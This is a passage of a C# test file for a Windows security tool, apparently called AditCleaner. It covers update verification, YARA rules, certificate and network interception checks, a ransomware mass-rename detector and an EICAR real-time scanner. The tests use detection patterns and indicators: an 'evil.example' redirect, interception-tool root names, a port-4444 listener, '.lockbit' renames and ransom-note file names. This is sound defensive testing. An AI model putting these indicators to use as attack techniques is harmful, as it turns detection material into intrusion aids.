            byte[] body = uri.AbsolutePath.EndsWith("recent.csv") ? Encoding.UTF8.GetBytes($"# \"first_seen_utc\",\"sha256_hash\"\n\"2026\", \"{h}\"\n") : payload;
            return Task.FromResult(new AditCleaner.Core.Updates.DownloadResult(body, redirect ?? uri));
        }, sources: sources);

    var r = await um.UpdateAsync("plain-http");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Failed && r.Message.Contains("HTTPS") && requested.Count == 0, "http rejected before download");
    redirect = new Uri("http://evil.example/x.zip");
    r = await um.UpdateAsync("yara-forge-core");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Failed && r.Message.Contains("tidak terenkripsi"), "redirect to http rejected");
    redirect = null;

    r = await um.UpdateAsync("yara-forge-core");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Updated && r.ContentVerified && r.Message.StartsWith("1 aturan"), r.Message);
    string first = r.ToVersion!;
    r = await um.UpdateAsync("yara-forge-core");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.UpToDate, "up to date");
    payload = v2;
    await Task.Delay(1100); // versions are timestamped per second
    r = await um.UpdateAsync("yara-forge-core");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Updated && r.Message.Contains("2 aturan") && r.Message.Contains("1 aturan dilewati"), r.Message);

    var (engine, status) = um.BuildYara(["yara-forge-core"]);
    Assert(engine is not null && engine.LoadedRuleCount == 7, status);
    Assert(engine!.ScanBytes("feed-marker-two"u8).Any(m => m.Rule == "Feed_Two"), "new rule active");
    var (cached, _) = um.BuildYara(["yara-forge-core"]);
    Assert(cached!.LoadedRuleCount == 7, "cache reused");

    var rb = um.Rollback("yara-forge-core");
    Assert(rb.Status == AditCleaner.Core.Updates.UpdateStatus.RolledBack && rb.ToVersion == first, rb.Message);
    var (afterRb, _) = um.BuildYara(["yara-forge-core"]);
    Assert(afterRb!.LoadedRuleCount == 6 && !afterRb.ScanBytes("feed-marker-two"u8).Any(), "rollback removes newer rules");
    engine.Dispose(); cached.Dispose(); afterRb.Dispose();
    var (none, _) = um.BuildYara([]);
    Assert(none!.LoadedRuleCount == 5, "disabled source not loaded");
    none.Dispose();

    r = await um.UpdateAsync("malwarebazaar-recent");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Failed && r.Message.Contains("Auth-Key"), "needs key");
    authKey = "SECRET-KEY-123";
    r = await um.UpdateAsync("malwarebazaar-recent");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Updated, r.Message);
    Assert(requested.Last().AbsoluteUri.Contains("SECRET-KEY-123"), "key used in request");
    var manifests = Directory.GetFiles(Path.Combine(work, "AditCleaner.Updates"), "manifest.json", SearchOption.AllDirectories);
    Assert(manifests.All(m => !File.ReadAllText(m).Contains("SECRET-KEY-123")), "key never stored");
    var hs = um.BuildHashStore(["malwarebazaar-recent"]);
    Assert(hs.Count == 1 && hs.Contains(h), "hash store built");
    Assert(um.Versions("yara-forge-core").Count == 2, "versions kept");
});

Test("Update Center against the real YARA Forge package (when available locally)", async () =>
{
    var forgeZip = Environment.GetEnvironmentVariable("ADIT_FORGE_ZIP");
    if (forgeZip is null || !File.Exists(forgeZip)) { Console.WriteLine("        (lewati: ADIT_FORGE_ZIP tidak diset)"); return; }
    var um = new AditCleaner.Core.Updates.UpdateManager(Path.Combine(work, "forge-updates"), builtinYara, _ => null,
        (uri, _) => Task.FromResult(new AditCleaner.Core.Updates.DownloadResult(File.ReadAllBytes(forgeZip), uri)));
    var r = await um.UpdateAsync("yara-forge-core");
    Assert(r.Status == AditCleaner.Core.Updates.UpdateStatus.Updated, r.Message);
    var (engine, status) = um.BuildYara(["yara-forge-core"]);
    Assert(engine is not null && engine.LoadedRuleCount > 4000, status);
    // Our own binaries must not trip the public rule set.
    foreach (var own in new[] { typeof(ScanEngine).Assembly.Location, typeof(AditCleaner.Reports.ReportFactory).Assembly.Location, typeof(AditCleaner.Data.SqliteStore).Assembly.Location })
    {
        var hits = engine!.ScanBytes(File.ReadAllBytes(own));
        Assert(hits.All(h => YaraXEngine.ScoreToRisk(h.Score) < RiskLevel.High), "FP on own binary: " + string.Join(",", hits.Select(h => h.Rule)));
    }
    Console.WriteLine($"        ({status})");
    engine!.Dispose();
});

// ================================ Scheduling ================================

TestSync("Scheduled task XML: next run, weekly/daily trigger, least privilege, escaping, round-trip", () =>
{
    var now = new DateTime(2026, 12, 22, 11, 0, 0); // Tuesday
    var def = new AditCleaner.Core.Scheduling.ScheduleDefinition
    {
        Job = AditCleaner.Core.Scheduling.ScheduledJob.QuickScan, Frequency = AditCleaner.Core.Scheduling.ScheduleFrequency.Weekly,
        Day = DayOfWeek.Sunday, Time = new TimeOnly(10, 30),
    };
    string exe = @"C:\Tools & Apps\AditCleaner\AditCleaner.exe";
    var xml = AditCleaner.Core.Scheduling.ScheduleInfo.BuildTaskXml(def, exe, "S-1-5-21-1-2-3-1001", now);
    var x = System.Xml.Linq.XDocument.Parse(xml);
    string V(string n) => x.Descendants().First(e => e.Name.LocalName == n).Value;
    Assert(V("StartBoundary") == "2026-12-27T10:30:00", V("StartBoundary"));
    Assert(V("RunLevel") == "LeastPrivilege" && V("LogonType") == "InteractiveToken" && V("MultipleInstancesPolicy") == "IgnoreNew", "principal/settings");
    Assert(V("Command") == exe && V("Arguments") == "--scheduled QuickScan", "action (escaped & round-tripped)");
    Assert(x.Descendants().Any(e => e.Name.LocalName == "Sunday"), "weekly day");
    var back = AditCleaner.Core.Scheduling.ScheduleInfo.ParseTaskXml(def.Job, xml);
    Assert(back == def, $"round trip {back}");

    var daily = def with { Frequency = AditCleaner.Core.Scheduling.ScheduleFrequency.Daily, Time = new TimeOnly(9, 0), Highest = true, SkipOnBattery = false };
    var dx = System.Xml.Linq.XDocument.Parse(AditCleaner.Core.Scheduling.ScheduleInfo.BuildTaskXml(daily, exe, "S", now));
    Assert(dx.Descendants().First(e => e.Name.LocalName == "StartBoundary").Value == "2026-12-23T09:00:00", "daily tomorrow");
    Assert(dx.Descendants().First(e => e.Name.LocalName == "RunLevel").Value == "HighestAvailable", "highest");

    Assert(AditCleaner.Core.Scheduling.ScheduleInfo.TryParseArgs(["--scheduled", "securityaudit"], out var job) && job == AditCleaner.Core.Scheduling.ScheduledJob.SecurityAudit, "args");
    Assert(!AditCleaner.Core.Scheduling.ScheduleInfo.TryParseArgs(["--scheduled"], out _) && !AditCleaner.Core.Scheduling.ScheduleInfo.TryParseArgs(["--scheduled", "rm"], out _), "bad args");
});


// ================================ v0.5: hardware, network baseline, certificates, snapshots, realtime, app update ================================

TestSync("Hardware: SMART attribute block parses; failing disk, wear, heat, battery health and trend are reported", () =>
{
    var smart = new byte[512];
    void Attr(int slot, int id, long raw) { int o = 2 + slot * 12; smart[o] = (byte)id; for (int b = 0; b < 6; b++) smart[o + 5 + b] = (byte)(raw >> (8 * b)); }
    Attr(0, 5, 12); Attr(1, 9, 30123); Attr(2, 194, 41); Attr(3, 197, 0);
    var attrs = AditCleaner.Core.Hardware.HardwareAnalyzer.ParseSmartAttributes(smart);
    Assert(attrs[5] == 12 && attrs[9] == 30123 && attrs[194] == 41 && attrs[197] == 0 && attrs.Count == 4, "smart attrs");

    var snap = new AditCleaner.Core.Hardware.HardwareSnapshot
    {
        Disks =
        {
            new() { Name = "Disk 0", Model = "Healthy SSD", MediaType = "SSD", HealthStatus = "Healthy", PredictFailure = false, TemperatureC = 40, WearPercent = 5 },
            new() { Name = "Disk 1", Model = "Old HDD", MediaType = "HDD", HealthStatus = "Warning", PredictFailure = true, TemperatureC = 57, ReallocatedSectors = 250 },
            new() { Name = "Disk 2", Model = "Worn SSD", MediaType = "SSD", WearPercent = 93 },
        },
        Thermals = { new("ACPI", "Zona termal", 45), new("ACPI", "CPU", 95) },
        Batteries = { new() { Name = "BAT0", DesignCapacityMWh = 50000, FullChargeCapacityMWh = 33000, CycleCount = 600 } },
    };
    var history = new List<AditCleaner.Core.Hardware.BatteryHistoryPoint>
    {
        new(DateTimeOffset.Now.AddDays(-60), 50000, 38000, 500), new(DateTimeOffset.Now, 50000, 33000, 600),
    };
    var f = AditCleaner.Core.Hardware.HardwareAnalyzer.Analyze(snap, history);
    Assert(!f.Any(x => x.Title.Contains("Healthy SSD")), "healthy disk silent");
    Assert(f.Any(x => x.Id == "HW-SMART-FAIL" && x.Risk == RiskLevel.Critical), "smart failure critical");
    Assert(f.Any(x => x.Id == "HW-DISK-WARNING"), "storage warning");
    Assert(f.Any(x => x.Id == "HW-DISK-TEMP" && x.Risk == RiskLevel.High), "hdd 57C high");
    Assert(f.Any(x => x.Id == "HW-DISK-REALLOC" && x.Risk == RiskLevel.High), "realloc");
    Assert(f.Any(x => x.Id == "HW-SSD-WEAR" && x.Risk == RiskLevel.High), "wear 93");
    Assert(f.Count(x => x.Id == "HW-TEMP") == 1, "only hot zone");
    Assert(f.Any(x => x.Id == "HW-BATTERY" && x.Risk == RiskLevel.Medium), "battery 66% medium");
    Assert(f.Any(x => x.Id == "HW-BATTERY-TREND"), "trend 10 points");
    Assert(snap.Batteries[0].HealthPercent == 66.0, "health percent");
    Assert(AditCleaner.Core.Hardware.HardwareAnalyzer.Score(f) == 0, "score floors at 0");
});

AditCleaner.Core.Monitoring.RootCertInfo Root(string store, string cn, string thumb, int ageDays = 2000) => new()
{
    Store = store, Thumbprint = thumb, Subject = $"CN={cn}, O={cn}", Issuer = $"CN={cn}, O={cn}",
    NotBefore = DateTime.Now.AddDays(-ageDays), NotAfter = DateTime.Now.AddYears(10),
};

TestSync("Root certificates: interception tools, adware, AV filters, user-only unknown roots are classified; public CAs stay silent", () =>
{
    var roots = new[]
    {
        Root("LocalMachine", "DigiCert Global Root G2", "A1"),
        Root("LocalMachine", "Microsoft Root Certificate Authority 2011", "A2"),
        Root("LocalMachine", "DO_NOT_TRUST_FiddlerRoot", "B1"),
        Root("LocalMachine", "Superfish, Inc.", "B2"),
        Root("LocalMachine", "Avast Web/Mail Shield Root", "B3"),
        Root("CurrentUser", "Totally Legit Root", "B4"),
        Root("LocalMachine", "Brand New Unknown Root", "B5", ageDays: 3),
        Root("LocalMachine", "Old Unknown Root", "B6"),
    };
    var f = AditCleaner.Core.Monitoring.RootCertificateAuditor.Audit(roots, DateTime.Now);
    string T(string t) => string.Join("|", f.Where(x => x.Evidence.Any(e => e.Contains(t))).Select(x => x.Risk));
    Assert(T("Thumbprint: A1") == "" && T("Thumbprint: A2") == "" && T("Thumbprint: B6") == "", "public/microsoft/old unknown machine roots silent");
    Assert(T("Thumbprint: B1") == "High", "fiddler high: " + T("Thumbprint: B1"));
    Assert(T("Thumbprint: B2") == "Critical", "superfish critical");
    Assert(T("Thumbprint: B3") == "Low", "av low");
    Assert(T("Thumbprint: B4") == "Medium", "user-only unknown medium");
    Assert(T("Thumbprint: B5") == "Medium", "new unknown medium");
});

TestSync("Network baseline: gateway MAC change, rogue DNS, proxy, capture adapter and new roots are reported once", () =>
{
    AditCleaner.Core.Audit.AdapterInfo Ad(string name, string desc, string mac, params string[] dns) =>
        new(name, desc, "Ethernet", "Up", mac, ["192.168.1.10"], ["192.168.1.1"], dns, 0, 0);
    var arp1 = new List<ArpEntry> { new(System.Net.IPAddress.Parse("192.168.1.1"), "aa-bb-cc-00-00-01", "Dynamic") };
    var arp2 = new List<ArpEntry> { new(System.Net.IPAddress.Parse("192.168.1.1"), "de-ad-be-ef-00-02", "Dynamic") };
    var snap1 = new NetworkSnapshot([], [Ad("Wi-Fi", "Intel Wi-Fi", "11-22-33-44-55-66", "192.168.1.1")], new ProxySettings(false, null, null, null), null, arp1);
    var snap2 = new NetworkSnapshot([], [Ad("Wi-Fi", "Intel Wi-Fi", "11-22-33-44-55-66", "192.168.1.1"), Ad("Ethernet 3", "Npcap Loopback Adapter", "02-00-4C-4F-4F-50")],
        new ProxySettings(true, "10.0.0.5:8080", null, null), null, arp2);
    var roots1 = new List<AditCleaner.Core.Monitoring.RootCertInfo> { Root("LocalMachine", "DigiCert Global Root G2", "A1") };
    var roots2 = roots1.Append(Root("LocalMachine", "mitmproxy", "C1")).Append(Root("LocalMachine", "GlobalSign Root R46", "C2")).ToList();
    var s1 = AditCleaner.Core.Monitoring.NetworkState.From(snap1, roots1, true, DateTimeOffset.Now.AddHours(-1));
    var s2 = AditCleaner.Core.Monitoring.NetworkState.From(snap2, roots2, true, DateTimeOffset.Now);
    Assert(s1.Gateways.Single().Mac == "AA:BB:CC:00:00:01", "gateway mac normalized");
    var rt = AditCleaner.Core.Monitoring.NetworkState.FromJson(s2.ToJson())!;
    var f = AditCleaner.Core.Monitoring.NetworkStateAnalyzer.Compare(s1, rt);
    Assert(f.Any(x => x.Id == "SNIFF-GW-MAC" && x.Risk == RiskLevel.High), "gateway mac high");
    Assert(f.Any(x => x.Id == "SNIFF-PROXY-CHANGED"), "proxy");
    Assert(f.Any(x => x.Id == "SNIFF-NEW-ADAPTER" && x.Risk == RiskLevel.Medium), "npcap medium");
    Assert(f.Any(x => x.Id == "SNIFF-NEW-ROOT" && x.Risk == RiskLevel.High && x.Title.Contains("mitmproxy")), "mitm root");
    Assert(!f.Any(x => x.Title.Contains("GlobalSign")), "public CA auto-update silent");
    Assert(AditCleaner.Core.Monitoring.NetworkStateAnalyzer.Compare(rt, rt).Count == 0, "no change → no findings");

    var snap3 = new NetworkSnapshot([], [Ad("Wi-Fi", "Intel Wi-Fi", "11-22-33-44-55-66", "185.12.64.200", "8.8.8.8")], null, null, arp1);
    var f3 = AditCleaner.Core.Monitoring.NetworkStateAnalyzer.Compare(s1, AditCleaner.Core.Monitoring.NetworkState.From(snap3, roots1, true, DateTimeOffset.Now));
    var dns = f3.Single(x => x.Id == "SNIFF-DNS-CHANGED");
    Assert(dns.Risk == RiskLevel.High && dns.Title.Contains("185.12.64.200") && !dns.Title.Contains("8.8.8.8"), "rogue dns only: " + dns.Title);
});

TestSync("System snapshot comparison: new autostart/task/port flagged, updates are info, unreadable categories are not 'removed'", () =>
{
    var c = SystemSnapshot.Categories.Startup;
    var a = new SystemSnapshot
    {
        At = DateTimeOffset.Now.AddDays(-1),
        Items =
        {
            new(c, "run|onedrive", "OneDrive", "\"C:\\OneDrive.exe\" /background", RiskLevel.Medium),
            new(SystemSnapshot.Categories.Software, "7-zip", "7-Zip", "23.01", RiskLevel.Low),
            new(SystemSnapshot.Categories.Task, "\\Old", "\\Old", "old.exe", RiskLevel.Medium),
            new(SystemSnapshot.Categories.Service, "svc", "Svc", "a.exe", RiskLevel.Medium),
        },
    };
    var b = new SystemSnapshot
    {
        Items =
        {
            new(c, "run|onedrive", "OneDrive", "\"C:\\OneDrive.exe\" /background", RiskLevel.Medium),
            new(c, "run|updater", "Updater", "C:\\Users\\a\\AppData\\Roaming\\x.exe", RiskLevel.Medium),
            new(SystemSnapshot.Categories.Software, "7-zip", "7-Zip", "24.08", RiskLevel.Low),
            new(SystemSnapshot.Categories.Port, "tcp:4444", "TCP 4444", "x.exe (0.0.0.0)", RiskLevel.Medium),
        },
        Unreadable = { SystemSnapshot.Categories.Service },
    };
    var ch = SnapshotComparer.Compare(SystemSnapshot.FromJson(a.ToJson())!, b);
    Assert(ch.Any(x => x.Kind == ChangeKind.Added && x.Label == "Updater" && x.Risk == RiskLevel.Medium), "new startup");
    Assert(ch.Any(x => x.Kind == ChangeKind.Added && x.Label == "TCP 4444"), "new port");
    Assert(ch.Single(x => x.Label == "7-Zip").Kind == ChangeKind.Changed && ch.Single(x => x.Label == "7-Zip").Risk == RiskLevel.None, "update info");
    Assert(ch.Any(x => x.Kind == ChangeKind.Removed && x.Label == "\\Old"), "task removed");
    Assert(!ch.Any(x => x.Category == SystemSnapshot.Categories.Service), "unreadable services skipped");
    Assert(ch[0].Risk == RiskLevel.Medium, "sorted by risk");
    Assert(SnapshotComparer.Compare(b, b).Count == 0 && SnapshotComparer.Summary([]).StartsWith("Tidak ada"), "identical");
});

TestSync("Ransomware detector: mass renames to one extension, ransom notes and bulk changes alert; normal activity does not; cooldown holds", () =>
{
    var t0 = DateTimeOffset.Now;
    var d = new MassChangeDetector(changeThreshold: 150, extensionThreshold: 20);
    MassChangeAlert? last = null;
    for (int i = 0; i < 30; i++)
    {
        var r = d.Record(new FileChangeEvent(t0.AddSeconds(i), FileChangeKind.Changed, $"C:\\Users\\a\\Documents\\f{i}.docx"));
        Assert(r is null, "30 edits is normal");
    }
    for (int i = 0; i < 25; i++)
        last ??= d.Record(new FileChangeEvent(t0.AddSeconds(31 + i * 0.5), FileChangeKind.Renamed, $"C:\\Users\\a\\Documents\\f{i}.docx.lockbit", $"C:\\Users\\a\\Documents\\f{i}.docx"));
    Assert(last is { Risk: RiskLevel.Critical } && last.Title.Contains(".lockbit"), "rename alert");
    Assert(d.Record(new FileChangeEvent(t0.AddSeconds(60), FileChangeKind.Renamed, "C:\\x\\y.lockbit", "C:\\x\\y.txt")) is null, "cooldown");

    var notes = new MassChangeDetector();
    MassChangeAlert? n = null;
    foreach (var dir in new[] { "A", "B", "C" })
        n ??= notes.Record(new FileChangeEvent(t0, FileChangeKind.Created, $"C:\\Users\\a\\{dir}\\HOW_TO_DECRYPT_FILES.txt"));
    Assert(n is { Risk: RiskLevel.High }, "ransom notes");
    Assert(!MassChangeDetector.LooksLikeRansomNote("C:\\readme.txt") && MassChangeDetector.LooksLikeRansomNote("C:\\RESTORE-MY-FILES.html"), "note names");

    var bulk = new MassChangeDetector(changeThreshold: 100);
    MassChangeAlert? bk = null;
    for (int i = 0; i < 120; i++) bk ??= bulk.Record(new FileChangeEvent(t0.AddMilliseconds(i * 100), FileChangeKind.Changed, $"C:\\Users\\a\\Pictures\\d{i % 7}\\p{i}.jpg"));
    Assert(bk is { Risk: RiskLevel.High }, "bulk across 7 folders");
    var slow = new MassChangeDetector(changeThreshold: 100);
    for (int i = 0; i < 300; i++) Assert(slow.Record(new FileChangeEvent(t0.AddSeconds(i * 2), FileChangeKind.Changed, $"C:\\p{i}.jpg")) is null, "spread over 10 min is fine");
});

Test("Real-time guard: a new EICAR file in a watched folder is scanned and flagged; clean files and partial downloads are not", async () =>
{
    string watched = Path.Combine(work, "rt-downloads"), docs = Path.Combine(work, "rt-docs");
    Directory.CreateDirectory(watched); Directory.CreateDirectory(docs);
    var events = new System.Collections.Concurrent.ConcurrentQueue<RealtimeEvent>();
    using var guard = new RealtimeGuard(Engine(), () => new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false }) { SettleTime = TimeSpan.FromMilliseconds(300) };
    guard.Event += events.Enqueue;
    guard.Start([watched], [docs]);
    Assert(guard.IsRunning && events.Any(e => e.Kind == RealtimeEventKind.Started), "started");
    File.WriteAllText(Path.Combine(watched, "notes.txt"), "hello world, nothing to see here");
    File.WriteAllBytes(Path.Combine(watched, "setup.exe.crdownload"), Eicar());
    File.WriteAllBytes(Path.Combine(watched, "game-crack.com"), Eicar());
    for (int i = 0; i < 100 && !events.Any(e => e.Kind == RealtimeEventKind.FileFlagged); i++) await Task.Delay(100);
    await Task.Delay(1500);
    var flagged = events.Where(e => e.Kind == RealtimeEventKind.FileFlagged).ToList();
    Assert(flagged.Count == 1 && flagged[0].Path!.EndsWith("game-crack.com") && flagged[0].Risk >= RiskLevel.High, "only EICAR flagged: " + string.Join(", ", flagged.Select(e => e.Path)));
    Assert(events.Any(e => e.Kind == RealtimeEventKind.FileScanned && e.Path!.EndsWith("notes.txt")), "clean file scanned");
    Assert(!events.Any(e => e.Path?.EndsWith(".crdownload") == true), "partial download skipped");
    guard.Stop();
    Assert(!guard.IsRunning, "stopped");
});

Test("App updater: release parsing, version compare, checksum lookup, verified download and tamper rejection", async () =>
{
    var installer = Encoding.UTF8.GetBytes("pretend installer bytes");
    string sha = Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(installer));
    string json = """
    {"tag_name":"v0.6.1","name":"Adit Cleaner 0.6.1","body":"Perbaikan","html_url":"https://github.com/o/r/releases/tag/v0.6.1","published_at":"2027-01-05T10:00:00Z",
     "assets":[{"name":"AditCleanerSetup-0.6.1.exe","browser_download_url":"https://github.com/o/r/releases/download/v0.6.1/AditCleanerSetup-0.6.1.exe","size":23},
               {"name":"SHA256SUMS.txt","browser_download_url":"https://github.com/o/r/releases/download/v0.6.1/SHA256SUMS.txt","size":90}]}
    """;
    var rel = AppUpdater.ParseRelease(json);
    Assert(rel.Version == new Version(0, 6, 1) && rel.InstallerName == "AditCleanerSetup-0.6.1.exe" && rel.ChecksumUrl!.EndsWith("SHA256SUMS.txt"), "parse");
    Assert(AppUpdater.IsNewer(rel.Version, new Version(0, 5, 0)) && !AppUpdater.IsNewer(new Version(0, 5, 0), new Version(0, 5, 0, 0)), "compare");
    Assert(AppUpdater.IsValidRepo("adit/AditCleaner") && !AppUpdater.IsValidRepo("../x") && !AppUpdater.IsValidRepo("a/b/c") && !AppUpdater.IsValidRepo(null), "repo validation");
    Assert(AppUpdater.FindChecksum($"{new string('0', 64)}  other.exe\n{sha} *AditCleanerSetup-0.6.1.exe\n", "AditCleanerSetup-0.6.1.exe") == sha, "sums lookup");
    Assert(AppUpdater.FindChecksum(sha.ToUpperInvariant() + "\n", "x.exe") == sha, "sidecar");

    bool tamper = false;
    Task<DownloadResult> Fake(Uri u, CancellationToken _)
    {
        var s = u.ToString();
        byte[] b = s.EndsWith("/latest") ? Encoding.UTF8.GetBytes(json)
            : s.EndsWith("SHA256SUMS.txt") ? Encoding.UTF8.GetBytes($"{sha}  AditCleanerSetup-0.6.1.exe\n")
            : tamper ? [.. installer, 1] : installer;
        return Task.FromResult(new DownloadResult(b, u));
    }
    string dir = Path.Combine(work, "appupd");
    var up = new AppUpdater(dir, Fake);
    var latest = await up.GetLatestAsync("o/r");
    var path = await up.DownloadVerifiedAsync(latest);
    Assert(File.ReadAllBytes(path).SequenceEqual(installer), "verified file written");
    tamper = true;
    try { await up.DownloadVerifiedAsync(latest); throw new Exception("tampered accepted"); }
    catch (InvalidDataException e) { Assert(e.Message.Contains("SHA-256 tidak cocok"), e.Message); }
    try { await up.DownloadVerifiedAsync(latest with { ChecksumUrl = null }); throw new Exception("unverifiable accepted"); }
    catch (InvalidDataException) { }
    var http = new AppUpdater(dir, (u, _) => Task.FromResult(new DownloadResult(Encoding.UTF8.GetBytes(json), new Uri("http://evil.example/x"))));
    try { await http.GetLatestAsync("o/r"); throw new Exception("http accepted"); } catch (InvalidDataException) { }
});

TestSync("Scheduler: new jobs have titles; monitor task XML is a logon trigger without time limit", () =>
{
    foreach (var j in Enum.GetValues<ScheduledJob>()) Assert(ScheduleInfo.Title(j).Length > 3 && ScheduleInfo.Description(j).Length > 10, j.ToString());
    Assert(ScheduleInfo.TryParseArgs(["--scheduled", "hardwarehealth"], out var job) && job == ScheduledJob.HardwareHealth, "parse new job");
    var xml = ScheduleInfo.BuildMonitorTaskXml(@"C:\Program Files\Adit & Co\AditCleaner.exe", "S-1-5-21-1");
    var x = System.Xml.Linq.XElement.Parse(xml);
    string V(string n) => x.Descendants().First(e => e.Name.LocalName == n).Value;
    Assert(x.Descendants().Any(e => e.Name.LocalName == "LogonTrigger") && V("ExecutionTimeLimit") == "PT0S" && V("Arguments") == "--monitor", "monitor xml");
    Assert(V("Command") == @"C:\Program Files\Adit & Co\AditCleaner.exe" && V("URI") == @"\AditCleaner\RealtimeMonitor" && V("RunLevel") == "LeastPrivilege", "escaping + uri");
});

Test("SQLite snapshots: stored per kind, newest first, pruned to the limit", async () =>
{
    var store = new AditCleaner.Data.SqliteStore(Path.Combine(work, "snap.db"));
    await store.InitializeAsync();
    for (int i = 0; i < 7; i++) await store.AddSnapshotAsync("network", "{\"n\":" + i + "}", keep: 5);
    await store.AddSnapshotAsync("hardware", "{}", keep: 5);
    var rows = await store.GetSnapshotsAsync("network", 50);
    Assert(rows.Count == 5 && rows[0].Json == "{\"n\":6}" && rows[^1].Json == "{\"n\":2}", "pruned newest-first");
    Assert((await store.GetSnapshotsAsync("hardware", 10)).Count == 1, "kinds separate");
});


TestSync("Reports v0.5: hardware, interception, system changes and real-time reports render to PDF/HTML/CSV/JSON", () =>
{
    var factory = new AditCleaner.Reports.ReportFactory([new("Komputer", "TEST-PC")], "0.5.0");
    var hw = new AditCleaner.Core.Hardware.HardwareSnapshot
    {
        Disks = { new() { Name = "Disk 0", Model = "Samsung SSD 980", MediaType = "SSD", BusType = "NVMe", SizeBytes = 500_000_000_000, HealthStatus = "Healthy", PredictFailure = false, TemperatureC = 44, WearPercent = 3, PowerOnHours = 1200 } },
        Thermals = { new("Thermal zone (ACPI)", "Zona termal TZ00", 52.3) },
        Batteries = { new() { Name = "BAT0", DesignCapacityMWh = 50000, FullChargeCapacityMWh = 36000, CycleCount = 400, ChargePercent = 80 } },
        Unavailable = { "Suhu GPU" },
    };
    var hist = new List<AditCleaner.Core.Hardware.BatteryHistoryPoint> { new(DateTimeOffset.Now.AddDays(-30), 50000, 37000, 380), new(DateTimeOffset.Now, 50000, 36000, 400) };
    var hwReport = factory.Hardware(hw, AditCleaner.Core.Hardware.HardwareAnalyzer.Analyze(hw, hist), hist);

    var roots = new List<RootCertInfo> { new() { Store = "LocalMachine", Thumbprint = "AA11", Subject = "CN=DO_NOT_TRUST_FiddlerRoot", Issuer = "CN=DO_NOT_TRUST_FiddlerRoot", NotBefore = DateTime.Now.AddDays(-5), NotAfter = DateTime.Now.AddYears(5) } };
    var cur = new NetworkState { Gateways = { new("192.168.1.1", "DE:AD:BE:EF:00:02", "Wi-Fi") }, DnsServers = { "192.168.1.1" }, RootCerts = roots, Adapters = { new("Wi-Fi", "Intel", "AA", "Wireless80211", "Up") } };
    var prev = new NetworkState { At = DateTimeOffset.Now.AddHours(-2), Gateways = { new("192.168.1.1", "AA:BB:CC:00:00:01", "Wi-Fi") }, DnsServers = { "192.168.1.1" }, Adapters = { new("Wi-Fi", "Intel", "AA", "Wireless80211", "Up") } };
    var netReport = factory.Interception(cur, prev, NetworkStateAnalyzer.Compare(prev, cur), RootCertificateAuditor.Audit(roots, DateTime.Now));

    var s1 = new SystemSnapshot { At = DateTimeOffset.Now.AddDays(-1) };
    var s2 = new SystemSnapshot { Items = { new(SystemSnapshot.Categories.Startup, "x", "Updater", "x.exe", RiskLevel.Medium) } };
    var chReport = factory.SystemChanges(s2, s1, SnapshotComparer.Compare(s1, s2));
    var rtReport = factory.Realtime(true, "Dimulai otomatis saat login.", [@"C:\Users\a\Downloads"], [@"C:\Users\a\Documents"],
        [new(DateTimeOffset.Now, RiskLevel.Critical, "Real-time", "File baru berbahaya: x.exe", @"EICAR\nC:\Users\a\Downloads\x.exe")], 30);

    string outDir = Path.Combine(work, "reports5");
    Directory.CreateDirectory(outDir);
    foreach (var r in new[] { hwReport, netReport, chReport, rtReport })
    {
        Assert(r.Summary.Count == 11, r.Kind + " summary");
        foreach (var fmt in Enum.GetValues<AditCleaner.Reports.ReportFormat>())
        {
            var path = Path.Combine(outDir, AditCleaner.Reports.ReportWriter.SuggestedFileName(r, fmt));
            AditCleaner.Reports.ReportWriter.Write(r, fmt, path);
            Assert(new FileInfo(path).Length > 200, $"{r.Kind} {fmt} written");
        }
    }
    string html = AditCleaner.Reports.HtmlReportWriter.Render(hwReport);
    Assert(html.Contains("Samsung SSD 980") && (html.Contains("72,0%") || html.Contains("72.0%")), "hardware html has disk and battery health");
    Assert(hwReport.ThreatsDetected.EndsWith("1 rendah/info"), "battery 72% → low: " + hwReport.ThreatsDetected);
    string nhtml = AditCleaner.Reports.HtmlReportWriter.Render(netReport);
    Assert(nhtml.Contains("AA:BB:CC:00:00:01") && nhtml.Contains("Alat penyadap HTTPS") && netReport.ThreatsDetected.StartsWith("2 tinggi"), "interception: " + netReport.ThreatsDetected);
    Assert(chReport.ThreatsDetected.StartsWith("1 perubahan perlu ditinjau"), chReport.ThreatsDetected);
    Assert(AditCleaner.Reports.HtmlReportWriter.Render(rtReport).Contains("x.exe") && rtReport.ThreatsDetected.StartsWith("1 peringatan"), rtReport.ThreatsDetected);
});

// ================================ Licensing client (v0.7) ================================

TestSync("Licensing client: token verification, and LicenseManager login→activate→revoke over a stub server", () =>
{
    (byte[] Pub, byte[] Priv) GenKey()
    {
        var g = new Ed25519KeyPairGenerator();
        g.Init(new Ed25519KeyGenerationParameters(new SecureRandom()));
        var kp = g.GenerateKeyPair();
        return (((Ed25519PublicKeyParameters)kp.Public).GetEncoded(), ((Ed25519PrivateKeyParameters)kp.Private).GetEncoded());
    }
    byte[] SignBytes(byte[] msg, byte[] priv)
    {
        var s = new Ed25519Signer();
        s.Init(true, new Ed25519PrivateKeyParameters(priv, 0));
        s.BlockUpdate(msg, 0, msg.Length);
        return s.GenerateSignature();
    }

    var (pub, priv) = GenKey();
    var verifier = new TokenVerifier(new Dictionary<string, byte[]> { ["k-test"] = pub },
        TrustedKeys.Issuer, TrustedKeys.Audience, TrustedKeys.Product);

    string SignToken(string plan)
    {
        var tok = new EntitlementToken
        {
            KeyId = "k-test", Issuer = TrustedKeys.Issuer, Audience = TrustedKeys.Audience, Product = TrustedKeys.Product,
            LicenseId = "lic1", CustomerId = "cust1", DeviceId = "hw-test", PlanCode = plan,
            Features = plan == "VVIP" ? [AditCleaner.Licensing.Features.RealtimeProtection, AditCleaner.Licensing.Features.PrioritySupport] : [AditCleaner.Licensing.Features.RealtimeProtection],
            IssuedAtUnix = DateTimeOffset.UtcNow.ToUnixTimeSeconds(),
            ExpiresAtUnix = DateTimeOffset.UtcNow.AddDays(30).ToUnixTimeSeconds(),
            OfflineValidUntilUnix = DateTimeOffset.UtcNow.AddHours(72).ToUnixTimeSeconds(),
            Nonce = Guid.NewGuid().ToString("N"),
        };
